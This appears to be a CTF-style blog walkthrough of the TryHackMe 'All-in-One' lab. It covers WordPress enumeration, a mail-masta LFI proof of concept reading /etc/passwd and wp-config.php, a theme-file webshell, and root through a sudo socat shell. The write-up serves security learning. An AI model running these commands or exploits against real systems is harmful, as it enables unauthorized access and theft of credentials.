---
title: "TryHackMe All-in-One Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-07-04 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,All-in-One,Walkthrough,Linux]
image :
    path : /assets/img/allinone/banner.png
---

- All-in-One is a Linux Easy level machine on TryHackMe , and as the name suggests it throws a little bit of everything at us . we chain a WordPress plugin LFI into RCE , hunt down a hidden password on the box to pivot to a real user , and finish with a clean little socat sudo misconfig for root .

| Name       | All-in-One |
| ---------- | ---------- |
| Level      | Easy       |
| Technology | Linux      |
| Platform   | Tryhackme  |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- as always i kicked things off with a full nmap scan to see what we are dealing with .

```bash
nmap -sC -sV -p- 10.201.52.124 --min-rate=4000 -oN result.txt
```

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.5
|_ftp-anon: Anonymous FTP login allowed (FTP code 230)
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
```

- so we have three ports open , anonymous FTP , SSH and a default Apache page on port 80 . the FTP anonymous login did not give me anything useful , so i moved on to the web server .

![](/assets/img/allinone/20250901110354.png)

![](/assets/img/allinone/20250901110759.png)

- the root page is just the default Apache page , so i started fuzzing for directories and quickly found a `/wordpress` endpoint .

![](/assets/img/allinone/20250901111012.png)

- and here we go , a WordPress site living under `/wordpress` .

![](/assets/img/allinone/20250901111127.png)

- WordPress means wpscan , so i ran it with my api token to enumerate plugins , themes and versions .

```bash
wpscan --url http://10.201.52.124/wordpress/ --enumerate --api-token <redacted>
```

- the scan identified WordPress 5.5.1 ( insecure ) along with a bunch of findings , the most interesting one being the vulnerable `mail-masta` plugin which is affected by a Local File Inclusion ( CVE-2016-10956 ) .

![](/assets/img/allinone/20250901111940.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- i grabbed the public PoC for the mail-masta LFI and used it to read files off the box .

```bash
python3 CVE-2016-10956_mail_masta.py -t http://10.201.52.124/wordpress/ -f /etc/passwd
```

- reading `/etc/passwd` confirmed the LFI works and showed me a real user on the box named `elyana` .

```
elyana:x:1000:1000:Elyana:/home/elyana:/bin/bash
```

- since this is WordPress , the obvious next target is `wp-config.php` , so i pulled that too .

```bash
python3 CVE-2016-10956_mail_masta.py -t http://10.201.52.124/wordpress/ -f /var/www/html/wordpress/wp-config.php
```

- and that leaked the database credentials .

```
define( 'DB_USER', 'elyana' );
define( 'DB_PASSWORD', 'H@ckme@123' );
```

![](/assets/img/allinone/20250901112125.png)

- now i wanted a shell , not just file reads . since i could authenticate to WordPress , i went the classic route of editing a theme file to drop a webshell . i used the `twentytwenty` theme's `404.php` and dropped my payload there .

```
http://10.201.1.22/wordpress/wp-content/themes/twentytwenty/404.php
```

![](/assets/img/allinone/20250901112147.png)

- hitting that 404 page gave me code execution as `www-data` , and i upgraded to a proper tty .

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

![](/assets/img/allinone/20250901123520.png)

- in `/home/elyana` there was a `user.txt` i could not read yet and a `hint.txt` telling me exactly what to do next .

```
www-data@ip-10-201-1-22:/home/elyana$ cat hint.txt
Elyana's user password is hidden in the system. Find it ;)
```

![](/assets/img/allinone/20250901123540.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- so elyana's password is hidden somewhere on the system . i uploaded linpeas and also enumerated everything owned by elyana .

```bash
find / -type f -user elyana 2>/dev/null
```

- that find pointed me at an interesting file sitting under the mysql config directory .

```
/etc/mysql/conf.d/private.txt
```

![](/assets/img/allinone/20250901123932.png)

- and there it was , elyana's password in plain text .

```
www-data@ip-10-201-1-22:$ cat /etc/mysql/conf.d/private.txt
user: elyana
password: E@syR18ght
```

- with those creds i just SSH'd in as elyana and grabbed the user flag .

```bash
ssh elyana@10.201.1.22
```

```bash
elyana@ip-10-201-1-22:~$ cat user.txt
```

- now for root . first thing i always check is sudo rights .

```bash
sudo -l
```

- elyana was allowed to run `socat` as root without a password , and socat is a well known GTFOBins entry . so i used it to spawn a root shell .

![](/assets/img/allinone/20250901124748.png)

```bash
sudo /usr/bin/socat stdin exec:/bin/bash
```

![](/assets/img/allinone/20250901124835.png)

- and that dropped me straight into a root shell to read the final flag .

```bash
root@ip-10-201-1-22:~# cat /root/root.txt
```

- and that's All-in-One done , a nice little box that chains a WordPress LFI to RCE , a hidden password for the pivot , and a one line socat sudo escalation for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
